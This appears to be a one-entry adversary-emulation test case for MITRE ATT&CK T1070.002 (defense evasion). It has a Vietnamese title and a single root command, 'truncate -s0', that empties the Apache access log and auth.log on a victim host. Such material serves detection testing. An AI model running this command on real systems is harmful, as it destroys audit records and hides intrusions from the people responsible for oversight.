# id: T1070.002-clear-logs
# attack: T1070.002
# tactic: defense-evasion
# name: Xoá trắng log truy cập Apache và auth.log
# executor: victim-root
truncate -s0 /var/log/apache2/access.log /var/log/auth.log
